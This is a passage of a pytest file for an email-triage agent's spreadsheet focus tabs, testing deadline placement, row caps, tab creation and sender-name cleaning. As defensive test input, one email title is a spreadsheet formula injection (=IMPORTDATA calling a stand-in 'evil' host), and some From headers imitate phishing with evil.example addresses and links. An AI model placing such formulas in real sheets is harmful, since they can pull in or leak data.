    assert _ft_place(first, second)[0] == wt.FOCUS_NONE, "the older row's action and date went with it"
    assert _ft_place(first, _ft_mail("second", 3, status="Ignore"))[0] == wt.FOCUS_NONE, "Ignore means the same"

    third = _ft_mail("third", 1, action="Confirm the venue.")
    place, process = _ft_place(first, second, third)
    assert place == wt.FOCUS_ACT
    row = _ft_tab_row(first, second, third)
    assert (row["Next action"], row["When"], row["Due date"]) == ("Confirm the venue.", "Waiting 1 day", ""), \
        "only what came after the Done row: not the older row's action, nor its date"

    # Marking an OLDER row leaves the newer ones open.
    older_done = _ft_mail("first", 5, action="Send the draft.", due=1, status="Done")
    row = _ft_tab_row(older_done, _ft_mail("second", 3, action="Send the signed copy."))
    assert row["Next action"] == "Send the signed copy." and row["Due date"] == ""


def test_the_done_rule_is_the_focus_tabs_alone_and_no_worktree_cell_moves():
    first = _ft_mail("first", 5, action="Send the draft.", due=1)
    second = _ft_mail("second", 3, action="Send the signed copy.", status="Done")
    _place, process = _ft_place(first, second)
    assert (process.next_action, process.due) == ("Send the draft.", FT_TODAY + timedelta(days=1)), \
        "the Worktree keeps its own rule: a thread is done when every row is"
    assert process.asks is True
    assert (wt.open_action(process), wt.open_deadlines(process)) == ("", ())
    cells = dict(zip(sl.WORKTREE_HEADERS, wt.values(process)))
    assert (cells["Next action"], cells["Due"]) == ("Send the draft.", "2026-12-09")
    by_hand = _proc(due=2, action="Reply")
    assert (wt.open_action(by_hand), wt.open_deadlines(by_hand)) == ("Reply", (FT_TODAY + timedelta(days=2),)), \
        "a process built without them reads as the Worktree does"


def test_the_tab_goes_by_the_earliest_open_deadline_that_has_not_slipped():
    """Rule 2."""
    old = _ft_mail("old", 21, due=-20, action="File the November return.")
    new = _ft_mail("new", 1, due=1, action="File the December return.")
    row = _ft_tab_row(old, new)
    assert (row["When"], row["Due date"], row["Next action"]) == ("Tomorrow", "Wed 9 Dec", "File the December return.")
    place, process = _ft_place(old, new)
    assert wt.focus_due(process, local=FT_NOW) == FT_TODAY + timedelta(days=1)
    assert process.due == FT_TODAY - timedelta(days=20), "the Worktree's Due cell is not touched"

    # Two that have not slipped: the earlier one. An overdue one inside the window leads.
    place, process = _ft_place(_ft_mail("a", 6, due=-3), _ft_mail("b", 1, due=2))
    assert place == wt.FOCUS_ACT and wt.focus_due(process, local=FT_NOW) == FT_TODAY - timedelta(days=3)
    # Every open deadline has slipped: the conversation has slipped, and is only counted.
    assert _ft_place(_ft_mail("a", 25, due=-20), _ft_mail("b", 20, due=-15))[0] == wt.FOCUS_SLIPPED
    # A slipped one beside one further out than three days: not on this tab, and not "slipped".
    assert _ft_place(_ft_mail("a", 25, due=-20), _ft_mail("b", 1, due=10))[0] == wt.FOCUS_NONE
    # A deadline she closed is no deadline; the day it stops slipping is day 14.
    assert _ft_place(_ft_mail("a", 21, due=-20, status="Done"), _ft_mail("b", 1, due=1))[0] == wt.FOCUS_ACT
    assert _ft_place(_ft_mail("a", 15, due=-14))[0] == wt.FOCUS_ACT
    view = wt.act_view(wt.build([old, new], today=FT_TODAY).all_open, local=FT_NOW)
    assert (view.total, view.overdue, view.slipped) == (1, 0, 0), "counted by the date the tab shows"


def test_row_two_says_exactly_what_clears_a_row():
    """Rule 3. A reply clears an undated row and not a dated one; the words say so."""
    assert sl.FOCUS_ACT_HOW == (
        "To clear a row, set its Status to Done or Ignore on the Inbox tab. Rows with no due date "
        "also clear when you reply. The agent rewrites this tab, so keep your notes on Inbox.")
    for words in (sl.FOCUS_ACT_HOW, sl.FOCUS_ACT_HOW_READING):
        assert "reply to the email" not in words and "Rows with no due date also clear when you reply" in words
    assert _ft_place(_ft_mail("ask", 2, due=1), _ft_reply("sent", 1))[0] == wt.FOCUS_ACT, "dated: stays"
    assert _ft_place(_ft_mail("ask", 2), _ft_reply("sent", 1))[0] == wt.FOCUS_NONE, "undated: leaves"
    marked = [_ft_mail("ask", 2, due=1, status="Done"), _ft_reply("sent", 1)]
    assert wt.build(marked, today=FT_TODAY).all_open == [], "marking it Done is what clears a dated row"


@pytest.mark.parametrize("dated,undated,shown_dated,shown_undated", [
    (150, 50, 70, 30),     # dated rows cannot fill the tab: thirty are held
    (150, 10, 90, 10),     # fewer undated than the reserve: they all show, the rest is dated
    (20, 200, 20, 80),     # few dated: the undated take what is left
    (60, 60, 60, 40),      # the reserve is a floor, not a share
    (40, 40, 40, 40),      # everything fits: nothing is cut
    (150, 0, 100, 0),
])
def test_part_of_the_cap_is_held_for_undated_requests_and_the_order_stays(dated, undated, shown_dated, shown_undated):
    """Rule 5."""
    assert (wt.FOCUS_MAX_ROWS, wt.FOCUS_UNDATED_RESERVED) == (100, 30)
    processes = [_proc(f"d{i:03d}", due=-(i % 14)) for i in range(dated)]
    processes += [_proc(f"u{i:03d}", waiting=i % 14) for i in range(undated)]
    view = wt.act_view(processes, local=FT_NOW)
    kinds = ["dated" if p.due is not None else "undated" for p in view.shown]
    assert (kinds.count("dated"), kinds.count("undated")) == (shown_dated, shown_undated)
    assert kinds == sorted(kinds), "dated first, then undated: the tab's order is unchanged"
    assert view.total == dated + undated and len(view.shown) == min(100, view.total)
    dues = [p.due for p in view.shown if p.due is not None]
    assert dues == sorted(dues) and (not dues or dues[0] == min(p.due for p in processes if p.due)), \
        "the dated rows kept are the most overdue ones"
    waits = [p.latest_at for p in view.shown if p.due is None]
    assert waits == sorted(waits, reverse=True), "and the undated ones the newest"


@pytest.mark.parametrize("header,name", [
    ("riya@acme.example (Riya Shah)", "Riya Shah"),
    ("Riya Shah (riya@acme.example) <riya@acme.example>", "Riya Shah"),
    ('"Riya Shah [riya@acme.example]" <riya@acme.example>', "Riya Shah"),
    ("riya@acme.example via DocuSign <dse@docusign.example>", "via DocuSign"),
    ('"Riya Shah <riya@acme.example>" <relay@lists.example>', "Riya Shah"),
    ("Riya Shah riya@acme.example", "Riya Shah"),
    # Nothing left of the name: the mailbox of the REAL address, never of one quoted in the name.
    ('"riya@acme.example" <relay@lists.example>', "relay"),
    ('"ceo@bank.example" <phish@evil.example>', "phish"),
    ("mailto:x@y.example <q@z.example>", "q"),
    # Links go too, with their brackets.
    ("See https://evil.example/login now <a@b.example>", "See now"),
    ('"Acme (www.acme.example)" <a@b.example>', "Acme"),
    ('"www.evil.example" <a@b.example>', "a"),
    # What is a name stays a name.
    ("Acme (Legal) <l@acme.example>", "Acme (Legal)"),
    ("O'Neil, Sam <s@x.example>", "O'Neil, Sam"),
    ("<undisclosed-recipients>", ""),
])
def test_from_is_a_name_with_no_address_and_no_link_in_it(header, name):
    """Defect 10."""
    shown = wt.display_name(header)
    assert shown == name
    assert "@" not in shown.replace(" @ ", "") and "://" not in shown and "www." not in shown.lower()


@pytest.mark.parametrize("hers", [
    "Act within 3 days ", "  Act within 3 days", "Act\u00a0within\u00a03\u00a0days", "act  WITHIN 3  days",
    "Act within 3 days\u200b", "Act within\u202f3 days",
])
def test_a_title_that_differs_only_in_spaces_or_case_is_still_hers(hers):
    """Defect 12. Sheets would let the agent add its tab beside such a title."""
    assert ft.same_title(hers, "Act within 3 days")
    assert ft.standing(_focus_meta(), {"Inbox": 1, hers: 9}, ft.ACT) == (ft.CLAIMED, None)
    assert not ft.same_title("Act within 30 days", "Act within 3 days")
    assert not ft.same_title("Actwithin3days", "Act within 3 days")
    assert ft.is_reserved(" inbox\u00a0") and ft.is_reserved("Work  tree") is False


def test_a_new_tabs_sheet_id_steps_over_every_id_a_marker_of_the_agents_still_names():
    """Defect 13. A deleted tab's marker keeps its id for good; a later tab
    under that id would be read as the deleted one."""
    meta = _focus_meta(
        ("agentos.a12.focus.later", "712200"),                       # a focus tab she deleted
        (sl.WORKTREE_MARKER_KEY, "712201"), (dash.MARKER_KEY, "712202"),
        (dash.WIRED_KEY, "inbox=712203;upcoming=712204;worktree=-"),
        (sl.ROWS_STAMP_KEY, "712205@1796225592@token"),              # not a sheet id: a sequence number
        ("someone.elses.key", "712205"),
    )
    assert ft.marked_ids(meta) == {712200, 712201, 712202, 712203, 712204}
    assert ft.free_sheet_id(ft.ACT, {1, 2}, meta) == 712205
    assert ft.free_sheet_id(ft.ACT, {1, 712205}, meta) == 712206
    assert ft.free_sheet_id(ft.ACT, {1, 2}) == ft.free_sheet_id(ft.ACT, {1, 2}, {}) == 712200


def test_the_creation_batch_clears_no_filter_and_a_content_write_always_does():
    """Defect 8."""
    created = ft.creation_requests({}, ft.ACT, sheet_id=5, index=0)
    assert not any("clearBasicFilter" in r for r in created), "a tab made in this batch has none"
    grid = ft.pending(ft.ACT)
    assert ft.content_requests(5, grid, stamp="s")[0] == {"clearBasicFilter": {"sheetId": 5}}
    assert [next(iter(r)) for r in ft.stamp_requests(5, "Not updated since …")] == ["updateCells"], \
        "the one-cell notice of a build that failed leaves her view alone"


# --------------------------------------------------------------------------- #
# Rule 2's edge, settled 2026-12-08: a slipped conversation with a recent ask
# --------------------------------------------------------------------------- #

def test_a_slipped_conversation_comes_back_undated_when_a_still_asked_email_arrived_lately_and_it_is_her_move():
    old = _ft_mail("old", 25, due=-20, action="Renew the licence.")
    older = _ft_mail("older", 30, due=-25, action="Send the form.", thread="t1")
    fresh = _ft_mail("fresh", 2, action="Tell us which office handles this.")

    place, process = _ft_place(older, old, fresh)
    assert place == wt.FOCUS_ACT, "the request that came two days ago is not hidden by dates nobody closed"
    assert wt.focus_due(process, local=FT_NOW) is None, "and it is on the tab WITHOUT a date"
    row = _ft_tab_row(older, old, fresh)
    assert (row["When"], row["Next action"], row["Due date"]) == (
        "Waiting 2 days", "Tell us which office handles this.", "")
    view = wt.act_view(wt.build([older, old, fresh], today=FT_TODAY).all_open, local=FT_NOW)
    assert (view.total, view.overdue, view.slipped) == (1, 0, 0), "on the tab, so not counted as slipped"

    today = _ft_mail("today", 0, action="Call back today.")
    assert _ft_tab_row(old, today)["When"] == "Came in today"
    # Exactly a fortnight: the last day it comes back.
    assert _ft_place(old, _ft_mail("edge", 14))[0] == wt.FOCUS_ACT
    assert _ft_place(old, _ft_mail("past", 15))[0] == wt.FOCUS_SLIPPED


def test_otherwise_a_conversation_whose_open_deadlines_have_all_slipped_stays_slipped():
    old = _ft_mail("old", 25, due=-20, action="Renew the licence.")
    # Nothing came lately.
    assert _ft_place(old, _ft_mail("b", 20, due=-15))[0] == wt.FOCUS_SLIPPED
    assert _ft_place(_ft_mail("lone", 20, due=-18))[0] == wt.FOCUS_SLIPPED
    # Something came lately, and asks nothing.
    assert _ft_place(old, _ft_mail("fyi", 2, action=None))[0] == wt.FOCUS_SLIPPED
    # She has answered the recent ask: the next move is theirs.
    place, process = _ft_place(old, _ft_mail("fresh", 3), _ft_reply("sent", 2))
    assert process.status == wt.STATUS_WAITING_ON_THEM and place == wt.FOCUS_SLIPPED
    # She marked the recent ask Done: everything up to it went with it (rule 1).
    assert _ft_place(old, _ft_mail("fresh", 2, status="Done"), _ft_mail("fyi", 1, action=None))[0] == wt.FOCUS_NONE
    # A process built by hand carries no arrival time for its ask: nothing is assumed.
    assert wt.focus_of(_proc(due=-15, waiting=1), local=FT_NOW) == wt.FOCUS_SLIPPED
    # And a deadline that has not slipped still decides alone.
    assert _ft_place(old, _ft_mail("soon", 2, due=1))[0] == wt.FOCUS_ACT
    assert _ft_place(old, _ft_mail("far", 2, due=9))[0] == wt.FOCUS_NONE


def test_a_row_that_came_back_sits_with_the_undated_ones_newest_first():
    back = [_ft_mail("o1", 25, due=-20, thread="back"), _ft_mail("f1", 3, thread="back", action="Reply to the back one.")]
    newer = [_ft_mail("n1", 1, thread="newer", action="Reply to the newer one.")]
    older = [_ft_mail("x1", 6, thread="older", action="Reply to the older one.")]
    dated = [_ft_mail("d1", 2, due=2, thread="dated", action="File it.")]
    tree = wt.build([*back, *newer, *older, *dated], today=FT_TODAY)
    view = wt.act_view(tree.all_open, local=FT_NOW)
    assert [p.thread_id for p in view.shown] == ["dated", "newer", "back", "older"]
    assert [wt.values(p)[sl.WORKTREE_HEADERS.index("Due")] for p in tree.processes if p.thread_id == "back"] == \
        [(FT_TODAY - timedelta(days=20)).isoformat()], "the Worktree's own Due cell still shows the old date"


# --------------------------------------------------------------------------- #
# Focus tabs (v2, S2) — the Sorter's readings and "Long-term". Rules only: a
# reading arrives here as a plain word, already checked against the facts it
# was made on (``sorter.effective_when``); no model, no sheet, no store.
# --------------------------------------------------------------------------- #

def test_the_words_for_a_reading_and_the_long_term_limit_are_the_sorters_and_the_stores():
    from app.services import firestore_repo
    from inbox_triage_agent import sorter

    assert (wt.READ_LATER, wt.READ_OPTIONAL) == (sorter.WHEN_LATER, sorter.WHEN_OPTIONAL) \
        == (firestore_repo.ROUTE_WHEN_LATER, firestore_repo.ROUTE_WHEN_OPTIONAL)
    assert wt.READ_NOW == sorter.WHEN_NOW == firestore_repo.ROUTE_WHEN_NOW
    assert wt.LATER_KEPT_SILENT_DAYS == firestore_repo.INBOX_ROUTES_KEEP_DAYS == 90, \
        "a reading the store has dropped cannot keep a row on the tab"
    assert wt.LATER_KEPT_SILENT_DAYS > wt.CLOSED_AFTER_SILENT_DAYS


@pytest.mark.parametrize("due,status,waiting,action,when,expected", [
    # (c) undated, her move, waited 14 days or less: Act unless it was read as later or optional
    (None, wt.STATUS_WAITING_ON_US, 1, "Reply", None, wt.FOCUS_ACT),          # not sorted yet counts as Act
    (None, wt.STATUS_WAITING_ON_US, 1, "Reply", "now", wt.FOCUS_ACT),
    (None, wt.STATUS_WAITING_ON_US, 1, "Reply", "later", wt.FOCUS_LONG),
    (None, wt.STATUS_WAITING_ON_US, 1, "Reply", "optional", wt.FOCUS_NONE),   # on neither tab
    (None, wt.STATUS_WAITING_ON_US, 1, "Reply", "someday", wt.FOCUS_ACT),     # a word nobody defined is no reading
    # undated and waited longer: "later" is a plan, not something that slipped
    (None, wt.STATUS_OVERDUE_REPLY, 20, "Reply", None, wt.FOCUS_SLIPPED),
    (None, wt.STATUS_OVERDUE_REPLY, 20, "Reply", "now", wt.FOCUS_SLIPPED),
    (None, wt.STATUS_OVERDUE_REPLY, 20, "Reply", "later", wt.FOCUS_LONG),
    (None, wt.STATUS_OVERDUE_REPLY, 20, "Reply", "optional", wt.FOCUS_NONE),
    # a due date decides alone, whatever was read and whoever owes the next move
    (0, wt.STATUS_WAITING_ON_US, 1, "Reply", "later", wt.FOCUS_ACT),
    (3, wt.STATUS_WAITING_ON_US, 1, "Reply", "optional", wt.FOCUS_ACT),
    (-3, wt.STATUS_OVERDUE_REPLY, 9, "Reply", "optional", wt.FOCUS_ACT),
    (4, wt.STATUS_WAITING_ON_US, 1, "Reply", None, wt.FOCUS_LONG),
    (4, wt.STATUS_WAITING_ON_US, 1, "Reply", "optional", wt.FOCUS_LONG),
    (4, wt.STATUS_WAITING_ON_US, 1, "Reply", "now", wt.FOCUS_LONG),
    (60, wt.STATUS_CHASING, 9, "", None, wt.FOCUS_LONG),
    # every date slipped: no usable date, so it is read like an undated one
    (-15, wt.STATUS_OVERDUE_REPLY, 20, "Reply", None, wt.FOCUS_SLIPPED),
    (-15, wt.STATUS_OVERDUE_REPLY, 20, "Reply", "later", wt.FOCUS_LONG),
    # undated and the other side owes the next move, or nothing is asked: neither tab
    (None, wt.STATUS_WAITING_ON_THEM, 1, "Reply", "later", wt.FOCUS_NONE),
    (None, wt.STATUS_CHASING, 5, "Reply", "later", wt.FOCUS_NONE),
    (None, wt.STATUS_WAITING_ON_US, 1, "", "later", wt.FOCUS_NONE),
])
def test_where_a_conversation_stands_once_the_sorter_has_read_it(due, status, waiting, action, when, expected):
    process = _proc(due=due, status=status, waiting=waiting, action=action)
    assert wt.focus_place(process, local=FT_NOW, when=when) == expected


def test_without_a_reading_the_rule_is_exactly_the_one_slice_one_shipped():
    cases = [_proc(due=d, status=s, waiting=w, action=a)
             for d in (None, -15, -14, -1, 0, 3, 4, 40)
             for s in (wt.STATUS_WAITING_ON_US, wt.STATUS_OVERDUE_REPLY, wt.STATUS_WAITING_ON_THEM, wt.STATUS_CHASING)
             for w in (0, 14, 15, 29) for a in ("Reply", "")]
    for process in cases:
        place = wt.focus_place(process, local=FT_NOW)
        assert wt.focus_of(process, local=FT_NOW) == (wt.FOCUS_NONE if place == wt.FOCUS_LONG else place)
    assert wt.focus_of(_proc(due=40), local=FT_NOW) == wt.FOCUS_NONE, "focus_of still answers for the Act tab only"


@pytest.mark.parametrize("due,waiting,when,expected", [
    (40, 45, None, wt.FOCUS_LONG),        # a date two months out outlives the 30-day close
    (40, 200, "optional", wt.FOCUS_LONG),
    (2, 45, None, wt.FOCUS_ACT),          # and moves to Act on its own when the date is near
    (-5, 45, None, wt.FOCUS_ACT),         # then the Act rules take over ...
    (-15, 45, None, wt.FOCUS_NONE),       # ... and past them it is closed, as before — not counted as slipped
    (None, 45, None, wt.FOCUS_NONE),      # undated and quiet with no reading: closed, as before
    (None, 45, "now", wt.FOCUS_SLIPPED),  # it HOLDS a reading that is not "later" any more: counted, never unseen
    (None, 91, "now", wt.FOCUS_NONE),     # past the window the reading itself is kept for
    (None, 45, "optional", wt.FOCUS_NONE),
    (None, 45, "later", wt.FOCUS_LONG),   # read as later: kept, up to the named limit
    (None, 90, "later", wt.FOCUS_LONG),
    (None, 91, "later", wt.FOCUS_NONE),
])
def test_a_conversation_the_worktree_closed_for_silence_stays_on_the_focus_tabs_only_while_it_is_a_plan(
    due, waiting, when, expected,
):
    process = _proc(due=due, status=wt.STATUS_OVERDUE_REPLY, waiting=waiting)
    assert wt.focus_place(process, local=FT_NOW, when=when, dormant=True) == expected


def test_a_build_keeps_quiet_plans_aside_and_changes_nothing_the_worktree_the_dashboard_or_the_plan_read():
    messages = [
        _ft_mail("live", 2, thread="live"),
        _ft_mail("dated", 45, due=40, thread="dated"),
        _ft_mail("undated", 45, thread="undated"),
        _ft_mail("edge", 91, thread="edge"),                       # one day of slack for the sheet's own zone
        _ft_mail("ancient", 120, thread="ancient"),
        _ft_mail("olddate", 45, due=-20, action=None, thread="olddate"),
        _ft_mail("done", 45, due=40, status="Done", thread="done"),
        _ft_mail("fyi", 45, action=None, thread="fyi"),
        wt.ThreadMessage(message_id="n", thread_id="noise", subject="Sale", category="newsletter_promo",
                         received_at=datetime(2026, 10, 20, 10, 0, tzinfo=sl_triage.TEAM_TIMEZONE),
                         action="Buy now.", deadline=FT_TODAY + timedelta(days=30), from_me=False),
    ]
    plain = wt.build(messages, today=FT_TODAY)
    kept = wt.build(messages, today=FT_TODAY, dormant=True)
    assert plain.dormant == [] and [p.thread_id for p in plain.all_open] == ["live"]
    assert (kept.processes, kept.total, kept.all_open, kept.untagged, kept.sent_used) == \
        (plain.processes, plain.total, plain.all_open, plain.untagged, plain.sent_used)
    assert sorted(p.thread_id for p in kept.dormant) == ["dated", "edge", "undated"]


def test_long_term_is_dated_soonest_first_then_no_date_newest_first_and_act_loses_what_was_read_as_later_or_optional():
    processes = [
        _proc("far", due=70), _proc("near", due=4), _proc("mid", due=20), _proc("act", due=3),
        _proc("l-old", waiting=9), _proc("l-new", waiting=1), _proc("opt", waiting=1),
        _proc("now", waiting=2), _proc("unread", waiting=2), _proc("slow", waiting=20),
    ]
    readings = {"l-old": "later", "l-new": "later", "opt": "optional", "now": "now",
                "act": "later", "far": "optional"}   # the last two are dated: never looked at
    long = wt.long_view(processes, local=FT_NOW, readings=readings)
    assert [p.thread_id for p in long.shown] == ["near", "mid", "far", "l-new", "l-old"]
    assert (long.total, long.overdue, long.slipped, long.undated) == (5, 0, 0, 2)
    act = wt.act_view(processes, local=FT_NOW, readings=readings)
    assert [p.thread_id for p in act.shown] == ["act", "now", "unread"]
    assert (act.total, act.slipped) == (3, 1)
    assert {p.thread_id for p in act.shown}.isdisjoint(p.thread_id for p in long.shown)

    # Without readings: slice one's Act tab, and a Long-term of dates alone.
    plain = wt.act_view(processes, local=FT_NOW)
    assert [p.thread_id for p in plain.shown] == ["act", "l-new", "opt", "now", "unread", "l-old"]
    assert [p.thread_id for p in wt.long_view(processes, local=FT_NOW).shown] == ["near", "mid", "far"]
    again = wt.long_view(list(reversed(processes)), local=FT_NOW, readings=readings)
    assert [p.thread_id for p in again.shown] == [p.thread_id for p in long.shown], "the same facts, the same rows"


def test_quiet_plans_join_both_tabs_by_the_same_rules_and_are_never_counted_as_slipped():
    processes = [_proc("near", due=4), _proc("l-new", waiting=1), _proc("slow", waiting=20)]
    dormant = [_proc("d-far", due=40, waiting=45), _proc("d-soon", due=1, waiting=45),
               _proc("d-late", waiting=45), _proc("d-none", waiting=45), _proc("d-gone", due=-15, waiting=45)]
    readings = {"l-new": "later", "d-late": "later"}
    long = wt.long_view(processes, local=FT_NOW, readings=readings, dormant=dormant)
    assert [p.thread_id for p in long.shown] == ["near", "d-far", "l-new", "d-late"]
    act = wt.act_view(processes, local=FT_NOW, readings=readings, dormant=dormant)
    assert [p.thread_id for p in act.shown] == ["d-soon"] and (act.total, act.slipped) == (1, 1)


def test_long_term_is_capped_like_act_and_keeps_the_true_total():
    processes = [_proc(f"t{i:03d}", waiting=i % 10) for i in range(130)]
    view = wt.long_view(processes, local=FT_NOW, readings={p.thread_id: "later" for p in processes})
    assert len(view.shown) == wt.FOCUS_MAX_ROWS and view.total == 130 and view.undated == 100


@pytest.mark.parametrize("due,words", [
    (4, "In 4 days"), (13, "In 13 days"), (14, "In 2 weeks"), (20, "In 2 weeks"), (59, "In 8 weeks"),
    (60, "In 2 months"), (200, "In 6 months"), (None, "No date"),
])
def test_long_term_says_when_in_days_weeks_or_months(due, words):
    assert ft.long_when(_proc(due=due), FT_NOW) == words
    assert not words.startswith(sl.FOCUS_OVERDUE_WORD) and words not in (sl.FOCUS_WHEN_TODAY, sl.FOCUS_WHEN_TOMORROW), \
        "nothing on this tab is red or amber"
    assert words.startswith(sl.FOCUS_IN_PREFIX) is (due is not None), "dated rows are green by the Act tab's own rule"


def test_long_term_is_the_second_focus_tab_with_its_own_marker_id_and_no_colour():
    assert ft.TABS == (ft.ACT, ft.LONG) and ft.by_key("long") is ft.LONG
    assert (ft.LONG.key, ft.LONG.title, ft.LONG.color, ft.LONG.marker_key) == (
        "long", "Long-term", None, "agentos.a12.focus.long")
    assert ft.LONG.preferred_sheet_id != ft.ACT.preferred_sheet_id
    assert (ft.ACT.after, ft.LONG.after) == (None, "act"), "it sits right of Act"
    assert (ft.ACT.sorted, ft.LONG.sorted) == (False, True), "it exists only where readings are applied"
    requests = ft.creation_requests(_focus_meta(), ft.LONG, sheet_id=712300, index=2)
    props = next(r["addSheet"]["properties"] for r in requests if "addSheet" in r)
    assert (props["sheetId"], props["title"], props["index"]) == (712300, "Long-term", 2)
    assert "tabColorStyle" not in props, "only the tab to open first has a colour"
    assert props["gridProperties"] == {"rowCount": 110, "columnCount": 7, "frozenRowCount": 3}
    marker = requests[-1]["createDeveloperMetadata"]["developerMetadata"]
    assert (marker["metadataKey"], marker["metadataValue"]) == ("agentos.a12.focus.long", "712300")
    sw._raw_only(requests, what="a focus tab")
    assert ft.free_sheet_id(ft.LONG, {712300}, _focus_meta((ft.ACT.marker_key, "712301"))) == 712302, \
        "past every id a tab holds and every id a marker of the agent's names"
    assert ft.note_for(ft.LONG, ft.CLAIMED).startswith('Your sheet already has a tab named "Long-term"')
    assert ft.note_for(ft.LONG, ft.DELETED) == 'You deleted the "Long-term" tab, so the agent stopped updating it.'


def _long(processes, readings=None, **kwargs) -> wt.Focus:
    return wt.long_view(processes, local=FT_NOW, readings=readings or {}, **kwargs)


@pytest.mark.parametrize("dated,later,reading,story,how", [
    (0, 0, False, "Nothing further out right now.",
     "Requests with a date more than 3 days away appear here on their own."),
    (0, 0, True, "Nothing further out right now.",
     "Still reading your last 90 days, so more will appear. "
     "Requests with a date more than 3 days away appear here on their own."),
    (1, 0, False, "1 conversation to plan for. It is not due in the next 3 days.",
     'A row moves to "Act within 3 days" on its own when its date is 3 days away. To clear one, set its '
     "Status to Done or Ignore on the Inbox tab. Rows with no date also clear when you reply."),
    (2, 3, False, "5 conversations to plan for. None is due in the next 3 days.", None),
    (2, 3, True, "5 conversations to plan for. None is due in the next 3 days.",
     "Still reading your last 90 days, so more will appear. "
     'A row moves to "Act within 3 days" on its own when its date is 3 days away.'),
    (2, 140, False, "142 conversations to plan for. None is due in the next 3 days. Showing the first 100.", None),
])
def test_long_term_rows_one_and_two_say_what_the_tab_is_and_how_a_row_leaves(dated, later, reading, story, how):
    processes = [_proc(f"d{i}", due=10 + i) for i in range(dated)] + [_proc(f"l{i:03d}", waiting=i % 9) for i in range(later)]
    view = _long(processes, {p.thread_id: "later" for p in processes})
    grid = ft.content(ft.LONG, view, local=FT_NOW, reading=reading)
    assert grid[0] == [story, "", "", "", "", "", ""]
    if how is not None:
        assert grid[1] == [how, "", "", "", "", "", ""]
    assert grid[2] == list(sl.FOCUS_HEADERS)


def test_a_long_term_row_and_its_footer():
    dated = _proc("d", due=14, title="Office lease renewal", action="Decide on the renewal terms.")
    silent = _proc("s", due=70, action="")
    later = _proc("l", waiting=6, title="=IMPORTDATA(\"http://evil\")", action="Send the budget inputs.")
    grid = ft.content(ft.LONG, _long([dated, silent, later], {"l": "later"}), local=FT_NOW, reading=False)
    assert grid[3] == ["In 2 weeks", "Decide on the renewal terms.", "Office lease renewal", "Riya Shah",
                       "Reply needed", "Tue 22 Dec", sl.message_link("m-d")]
    assert grid[4][:2] == ["In 2 months", "Open the email to see what is needed."] and grid[4][5] == "Tue 16 Feb 2027"
    assert grid[5] == ["No date", "Send the budget inputs.", "=IMPORTDATA(\"http://evil\")", "Riya Shah",
                       "Reply needed", "", sl.message_link("m-l")]
    assert grid[6] == [""] * 7 and len(grid) == 8
    assert grid[7][0] == ('"No date" means the email named no deadline and read as "when you can". '
                          "The agent can be wrong, so check anything that matters.")
    requests = ft.content_requests(712300, grid, stamp="Updated Tue 8 Dec at 12:00 pm (GMT+5:30)")
    sw._views_only(requests, {712300})
    sw._raw_only(requests, what="a view")

    only_dated = ft.content(ft.LONG, _long([dated, silent]), local=FT_NOW, reading=False)
    assert len(only_dated) == 5, "no footer when nothing on it is undated and nothing was cut"
    full = [_proc(f"l{i:03d}", waiting=i % 9) for i in range(142)]
    capped = ft.content(ft.LONG, _long(full, {p.thread_id: "later" for p in full}), local=FT_NOW, reading=False)
    assert len(capped) == 3 + 100 + 1 + 2 == ft.LAST_ROW
    assert capped[-2][0] == "42 more are not shown. They move up as you clear the rows above."
    assert capped[-1][0].startswith('"No date" means')



def test_the_act_tab_content_is_what_it_was_for_a_build_without_readings():
    processes = [_proc("late", due=-2), _proc("soon", due=1), _proc("new", waiting=0), _proc("far", due=30)]
    before = ft.content(ft.ACT, wt.act_view(processes, local=FT_NOW), local=FT_NOW, reading=False)
    after = ft.content(ft.ACT, wt.act_view(processes, local=FT_NOW, readings={}, dormant=[]), local=FT_NOW, reading=False)
    assert before == after and [row[0] for row in before[3:6]] == ["Overdue 2 days", "Tomorrow", "Came in today"]


# --------------------------------------------------------------------------- #
# S2 fix pass, 2026-12-08 — several askers in one thread (F), who the requester
# is by address (G), an email triage could not read (H), the From header cap (J)
# --------------------------------------------------------------------------- #

import dataclasses as _dc  # noqa: E402

CLIENT = '"Meera Iyer" <meera@client.example>'
CC = '"Arun Rao" <arun@client.example>'


def _from(message: wt.ThreadMessage, sender: str, **changes) -> wt.ThreadMessage:
    return _dc.replace(message, sender=sender, **changes)


def _only(*messages) -> wt.Process:
    tree = wt.build(list(messages), today=FT_TODAY)
    (process,) = tree.all_open
    return process


def test_the_askers_of_a_conversation_are_carried_by_address_and_change_no_worktree_cell():
    ask = _from(_ft_mail("a", 3, action="Sign and return the NDA."), CLIENT, summary="Meera asks for the signed NDA.")
    cc = _from(_ft_mail("b", 1, action="Fill in the feedback survey."), CC, summary="Arun adds an optional survey.")
    fyi = _from(_ft_mail("c", 2, action=None), '"Riya Shah" <riya@acme.example>')
    both = _only(ask, fyi, cc)
    assert both.focus_askers == ("arun@client.example", "meera@client.example") and wt.many_askers(both)
    assert (both.focus_asked_by, both.focus_asked_by_address) == ("Arun Rao", "arun@client.example"), \
        "the newest open ask, by address"
    assert (both.latest_from_address, both.focus_asker_started) == ("arun@client.example", False), \
        "the CC did not start the thread: its title is not the CC's words"
    alone = _only(ask, fyi)
    assert alone.focus_askers == ("meera@client.example",) and not wt.many_askers(alone)
    assert (alone.focus_asked_by_address, alone.latest_from_address, alone.focus_asker_started) == \
        ("meera@client.example", "riya@acme.example", True)
    # A row she marked takes its ask — and its asker — with it; a From with no address is its own asker.
    assert _only(_from(ask, CLIENT, user_status="Done"), cc).focus_askers == ("arun@client.example",)
    nameless = _only(_from(ask, "Meera Iyer"), cc)
    assert nameless.focus_askers == ("", "arun@client.example") and wt.many_askers(nameless)
    assert not wt.many_askers(_proc()), "nothing is assumed of a process built by hand"
    # Not one Worktree cell is made of any of it.
    plain = [_dc.replace(m, sender="") for m in (ask, fyi, cc)]
    assert wt.values(_only(*plain)) == wt.values(both)


def test_with_several_askers_the_most_urgent_ask_decides_and_no_reading_is_applied():
    client = _from(_ft_mail("a", 2, action="Sign and return the NDA."), CLIENT)
    # The CC adds an ask of his own with a date six weeks out: slice one let that date decide for
    # the whole thread, and the client's undated request was on no tab.
    far = _only(client, _from(_ft_mail("b", 1, due=40, action="Book the offsite venue."), CC))
    assert wt.focus_place(far, local=FT_NOW) == wt.FOCUS_ACT == wt.focus_of(far, local=FT_NOW)
    assert wt.focus_due(far, local=FT_NOW) == FT_TODAY + timedelta(days=40)
    assert wt.tab_due(far, local=FT_NOW) is None, "it is on Act for the undated ask: shown as an undated row"
    row = dict(zip(sl.FOCUS_HEADERS, ft.content(ft.ACT, wt.act_view([far], local=FT_NOW), local=FT_NOW,
                                                reading=False)[3]))
